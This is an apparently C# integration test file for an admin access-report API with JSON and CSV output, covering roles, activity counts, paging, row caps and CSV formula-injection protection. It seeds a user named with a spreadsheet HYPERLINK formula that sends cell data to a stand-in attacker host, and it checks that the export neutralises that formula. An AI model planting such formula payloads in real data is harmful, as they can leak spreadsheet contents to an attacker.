using System.Net;
using System.Text;
using System.Text.Json;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.DependencyInjection;
using SecureLearn.Application.Abstractions;
using SecureLearn.Application.Common;
using SecureLearn.Application.Features.Security;
using SecureLearn.Domain.Constants;
using SecureLearn.Domain.Entities;
using SecureLearn.Web.IntegrationTests.Auth;
using SecureLearn.Web.IntegrationTests.Database;

namespace SecureLearn.Web.IntegrationTests.Reports;

/// <summary>GET /api/admin/reports/access (JSON) and access.csv: roles per offering, activity counts, filters, paging, CSV format.</summary>
[Collection(DatabaseTestGroup.Name)]
public sealed class AccessReportTests(TestDatabaseFixture database) : ReportTestBase(database)
{
    private const string HyperlinkName = "=HYPERLINK(\"http://evil.example/?x=\"&A1,\"click\")";
    private Guid _directorId;
    private Guid _offering;
    private Guid _ta;
    private Guid _lecturer;
    private Guid _formula;

    private async Task<Guid> RoleIdAsync(string name) => await QueryAsync(db => db.Roles.Where(r => r.Name == name).Select(r => r.Id).SingleAsync());

    // A director with one offering (made through the API), a TA with a current course role, a lecturer whose course role ended two
    // hours ago, a person with a long-ended role (outside the window), and a user whose name is a spreadsheet formula.
    private async Task SeedWorldAsync()
    {
        var (director, directorId) = await NewDirectorAsync();
        using var _ = director;
        _directorId = directorId;
        _offering = await CreateOfferingAsync(director, await CreateCourseAsync(director, "CS101"));

        _ta = await TestAccounts.CreateAsync(Factory, "ta.alpha@example.edu", TestAccounts.StrongPassword, "Tess Alpha", true, RoleNames.TA);
        _lecturer = await TestAccounts.CreateAsync(Factory, "lecturer.beta@example.edu", TestAccounts.StrongPassword, "Leo Beta", true, RoleNames.Lecturer);
        var past = await TestAccounts.CreateAsync(Factory, "past.gamma@example.edu", TestAccounts.StrongPassword, "Pat Gamma", true);
        _formula = await TestAccounts.CreateAsync(Factory, "+formula@example.edu", TestAccounts.StrongPassword, HyperlinkName, true, RoleNames.Student);
        var taRole = await RoleIdAsync(RoleNames.TA);
        var lecturerRole = await RoleIdAsync(RoleNames.Lecturer);

        await SeedAsync(
            UserRole.ForOffering(_ta, taRole, _offering, _directorId, Now.AddDays(-10), null),
            UserRole.ForOffering(_lecturer, lecturerRole, _offering, _directorId, Now.AddDays(-10), Now.AddHours(-2)),
            UserRole.ForOffering(past, taRole, _offering, _directorId, Now.AddDays(-20), Now.AddDays(-5)),
            // Activity of the TA inside the window.
            Session(_ta, IpA, Now.AddHours(-6)),
            Session(_ta, IpB, Now.AddHours(-3)),
            Session(_ta, IpA, Now.AddDays(-4)), // outside the window
            Ok("ta.alpha@example.edu", IpA, Now.AddHours(-6)),
            Fail("ta.alpha@example.edu", IpB, Now.AddHours(-5)),
            Fail("ta.alpha@example.edu", IpB, Now.AddHours(-4), "locked_out"),
            Audit(AuditActions.LoginSucceeded, Now.AddHours(-6), _ta, "user", _ta.ToString()),
            Audit(AuditActions.MaterialUpload, Now.AddHours(-5), _ta, "material", "m-1", ip: IpA, correlationId: "corr-m1"),
            Audit(AuditActions.GradeUpdate, Now.AddHours(-4), _ta, "grade", "g-1", """{"mark":7777.5,"feedback":"LEAK-ME"}""", """{"mark":8888.5,"feedback":"LEAK-ME-TOO"}"""),
            Audit(AuditActions.AccessDenied, Now.AddHours(-3), _ta, "endpoint", null, newValues: """{"route":"x"}"""));
    }

    private static string[] EmailsOf(JsonElement report) =>
        report.GetProperty("items").EnumerateArray().Select(u => u.GetProperty("email").GetString()!).ToArray();

    private static JsonElement UserOf(JsonElement report, string email) =>
        report.GetProperty("items").EnumerateArray().Single(u => u.GetProperty("email").GetString() == email);

    [DbFact]
    public async Task The_json_report_lists_roles_per_offering_and_the_activity_of_each_user()
    {
        await SeedWorldAsync();

        var report = await OkJsonAsync($"/api/admin/reports/access?{Around()}&pageSize=100");

        report.GetProperty("maxItemsPerSection").GetInt32().ShouldBe(25);
        EmailsOf(report).ShouldBe(EmailsOf(report).OrderBy(e => e.ToUpperInvariant(), StringComparer.Ordinal).ToArray()); // ordered by email
        EmailsOf(report).ShouldContain("ta.alpha@example.edu");

        var ta = UserOf(report, "ta.alpha@example.edu");
        ta.GetProperty("fullName").GetString().ShouldBe("Tess Alpha");
        ta.GetProperty("isActive").GetBoolean().ShouldBeTrue();
        var roles = ta.GetProperty("roles").EnumerateArray().ToArray();
        roles.Length.ShouldBe(2); // the global marker and the course row
        var course = roles.Single(r => r.GetProperty("scope").GetString() == "course");
        course.GetProperty("role").GetString().ShouldBe("TA");
        course.GetProperty("offeringId").GetGuid().ShouldBe(_offering);
        course.GetProperty("courseCode").GetString().ShouldBe("CS101");
        course.GetProperty("academicYear").GetString().ShouldBe("2025/26");
        course.GetProperty("term").GetString().ShouldBe("Semester 1");
        course.GetProperty("isCurrent").GetBoolean().ShouldBeTrue();
        course.GetProperty("validUntil").ValueKind.ShouldBe(JsonValueKind.Null);
        course.GetProperty("assignedBy").GetGuid().ShouldBe(_directorId);
        course.GetProperty("assignedByEmail").GetString().ShouldBe(DirectorEmail);
        var marker = roles.Single(r => r.GetProperty("scope").GetString() == "global");
        marker.GetProperty("offeringId").ValueKind.ShouldBe(JsonValueKind.Null);
        marker.GetProperty("courseCode").ValueKind.ShouldBe(JsonValueKind.Null);

        ta.GetProperty("sessions").GetProperty("total").GetInt32().ShouldBe(2); // the 4-day-old session is outside the window
        ta.GetProperty("sessions").GetProperty("items").GetArrayLength().ShouldBe(2);
        ta.GetProperty("sessions").GetProperty("items")[0].GetProperty("ipAddress").GetString().ShouldBe(IpB.ToString()); // newest first
        ta.GetProperty("loginAttempts").GetProperty("succeeded").GetInt32().ShouldBe(1);
        ta.GetProperty("loginAttempts").GetProperty("failed").GetInt32().ShouldBe(2);
        ta.GetProperty("loginAttempts").GetProperty("items").GetArrayLength().ShouldBe(3);
        ta.GetProperty("privilegedActions").GetProperty("total").GetInt32().ShouldBe(2); // material.upload + grade.update (login and denial do not count)
        var actions = ta.GetProperty("privilegedActions").GetProperty("items").EnumerateArray().ToArray();
        actions.Select(a => a.GetProperty("action").GetString()).ShouldBe([AuditActions.GradeUpdate, AuditActions.MaterialUpload]);
        actions[1].GetProperty("entityId").GetString().ShouldBe("m-1");
        actions[1].GetProperty("correlationId").GetString().ShouldBe("corr-m1");
        ta.GetProperty("accessDeniedCount").GetInt32().ShouldBe(1);

        // The role that ended two hours ago is part of this window and is not current; the long-ended one is not in the window.
        var lecturerCourse = UserOf(report, "lecturer.beta@example.edu").GetProperty("roles").EnumerateArray().Single(r => r.GetProperty("scope").GetString() == "course");
        lecturerCourse.GetProperty("isCurrent").GetBoolean().ShouldBeFalse();
        UserOf(report, "past.gamma@example.edu").GetProperty("roles").GetArrayLength().ShouldBe(0);

        // No raw audit values anywhere in the report.
        var text = report.GetRawText();
        text.ShouldNotContain("7777", Case.Sensitive);
        text.ShouldNotContain("8888", Case.Sensitive);
        text.ShouldNotContain("LEAK-ME", Case.Sensitive);
        text.ShouldNotContain("oldValues", Case.Sensitive);
        text.ShouldNotContain("newValues", Case.Sensitive);
    }

    [DbFact]
    public async Task The_user_filter_and_the_paging_work_and_an_unknown_user_is_404()
    {
        await SeedWorldAsync();

        var one = await OkJsonAsync($"/api/admin/reports/access?{Around()}&userId={_ta}");
        one.GetProperty("totalCount").GetInt32().ShouldBe(1);
        EmailsOf(one).ShouldBe(["ta.alpha@example.edu"]);

        (await StatusOfAsync($"/api/admin/reports/access?{Around()}&userId={Guid.NewGuid()}")).ShouldBe(HttpStatusCode.NotFound);
        (await StatusOfAsync($"/api/admin/reports/access.csv?{Around()}&userId={Guid.NewGuid()}")).ShouldBe(HttpStatusCode.NotFound);

        var whole = EmailsOf(await OkJsonAsync($"/api/admin/reports/access?{Around()}&pageSize=100"));
        var pieced = new List<string>();
        var pages = (int)Math.Ceiling(whole.Length / 2.0);
        for (var page = 1; page <= pages; page++)
        {
            var piece = await OkJsonAsync($"/api/admin/reports/access?{Around()}&pageSize=2&page={page}");
            piece.GetProperty("totalCount").GetInt32().ShouldBe(whole.Length);
            pieced.AddRange(EmailsOf(piece));
        }

        pieced.ShouldBe(whole);
    }

    [DbFact]
    public async Task The_csv_has_the_documented_headers_quoting_and_formula_protection()
    {
        await SeedWorldAsync();

        using var response = await Admin.GetAsync($"/api/admin/reports/access.csv?{Around()}");

        response.StatusCode.ShouldBe(HttpStatusCode.OK);
        response.Content.Headers.ContentType!.ToString().ShouldBe("text/csv; charset=utf-8");
        response.Content.Headers.ContentDisposition!.DispositionType.ShouldBe("attachment");
        response.Content.Headers.ContentDisposition.FileNameStar.ShouldBe($"access-report-{Factory.Clock.UtcNow:yyyy-MM-dd}.csv");
        response.Content.Headers.GetValues("Content-Disposition").Single().ShouldStartWith($"attachment; filename=\"access-report-{Factory.Clock.UtcNow:yyyy-MM-dd}.csv\"");
        response.Headers.CacheControl!.NoStore.ShouldBeTrue();
        response.Headers.GetValues("X-Content-Type-Options").Single().ShouldBe("nosniff");

        var bytes = await response.Content.ReadAsByteArrayAsync();
        (bytes.Length >= 3 && bytes[0] == 0xEF && bytes[1] == 0xBB && bytes[2] == 0xBF).ShouldBeFalse(); // no BOM
        var text = Encoding.UTF8.GetString(bytes);
        text.ShouldEndWith("\r\n");
        var rows = ParseCsv(text);
        rows[0].ShouldBe(
        [
            "user_id", "email", "full_name", "is_active", "role", "scope", "course_code", "academic_year", "term", "offering_id",
            "valid_from", "valid_until", "is_current", "assigned_by_email", "sessions_in_window", "logins_succeeded", "logins_failed",
            "last_login_at", "privileged_actions", "access_denied",
        ]);
        rows.ShouldAllBe(r => r.Count == 20);

        // The formula user: the name and the e-mail both start with a dangerous character and get a leading apostrophe.
        var formula = rows.Single(r => r[0] == _formula.ToString());
        formula[2].ShouldBe("'" + HyperlinkName);
        formula[1].ShouldBe("'+formula@example.edu");
        text.ShouldContain("\"'=HYPERLINK(\"\"http://evil.example/?x=\"\"&A1,\"\"click\"\")\"", Case.Sensitive); // RFC 4180: quotes doubled
        rows.Skip(1).SelectMany(r => r).Where(c => c.Length > 0).ShouldAllBe(c => !"=+-@\t\r".Contains(c[0]));

        // One line per user and role, with the user's counts repeated; the TA has two roles.
        var ta = rows.Where(r => r[1] == "ta.alpha@example.edu").ToArray();
        ta.Length.ShouldBe(2);
        var taCourse = ta.Single(r => r[5] == "course");
        taCourse.Skip(4).Take(6).ToArray().ShouldBe(["TA", "course", "CS101", "2025/26", "Semester 1", _offering.ToString()]);
        taCourse[12].ShouldBe("true");
        taCourse[13].ShouldBe(DirectorEmail);
        taCourse.Skip(14).ToArray().Select(c => c).Take(3).ShouldBe(["2", "1", "2"]);
        taCourse[18].ShouldBe("2");
        taCourse[19].ShouldBe("1");
        // A user without any role in the window still has exactly one line, with empty role cells.
        var past = rows.Single(r => r[1] == "past.gamma@example.edu");
        past[4].ShouldBe(string.Empty);
        past[5].ShouldBe(string.Empty);
        // Valid ISO dates.
        DateTimeOffset.Parse(taCourse[10], System.Globalization.CultureInfo.InvariantCulture).ShouldBeLessThan(Now);
    }

    [DbFact]
    public async Task The_csv_refuses_to_pass_its_row_cap()
    {
        await SeedWorldAsync();
        await using var scope = Factory.Services.CreateAsyncScope();
        var gateway = scope.ServiceProvider.GetRequiredService<IAccessReportGateway>();
        var window = new ReportWindow(Now.AddDays(-1), Now.AddHours(1));

        var tooMany = await gateway.ListCsvRowsAsync(window, null, 3, Now, CancellationToken.None);
        tooMany.IsSuccess.ShouldBeFalse();
        tooMany.Error!.Kind.ShouldBe(ErrorKind.Validation);
        tooMany.Error.Code.ShouldBe("report.too_large");

        var fine = await gateway.ListCsvRowsAsync(window, _ta, 3, Now, CancellationToken.None);
        fine.IsSuccess.ShouldBeTrue();
        fine.Value!.Count.ShouldBe(2);

        var tooManyForOne = await gateway.ListCsvRowsAsync(window, _ta, 1, Now, CancellationToken.None);
        tooManyForOne.Error!.Code.ShouldBe("report.too_large");
        SecurityReportRules.MaxCsvRows.ShouldBe(50_000);
    }

    // A small RFC 4180 reader for the tests: quoted cells, doubled quotes, CRLF inside quotes.
    private static List<List<string>> ParseCsv(string text)
    {
        var rows = new List<List<string>>();
        var row = new List<string>();
        var cell = new StringBuilder();
        var quoted = false;
        for (var i = 0; i < text.Length; i++)
        {
            var c = text[i];
            if (quoted)
            {
                if (c == '"' && i + 1 < text.Length && text[i + 1] == '"')
                {
                    cell.Append('"');
                    i++;
                }
                else if (c == '"')
                {
                    quoted = false;
                }
                else
                {
                    cell.Append(c);
                }
            }
            else if (c == '"')
            {
                quoted = true;
            }
            else if (c == ',')
            {
                row.Add(cell.ToString());
                cell.Clear();
            }
            else if (c == '\r' && i + 1 < text.Length && text[i + 1] == '\n')
            {
                row.Add(cell.ToString());
                cell.Clear();
                rows.Add(row);
                row = [];
                i++;
            }
            else
            {
                cell.Append(c);
            }
        }

        return rows;
    }
}
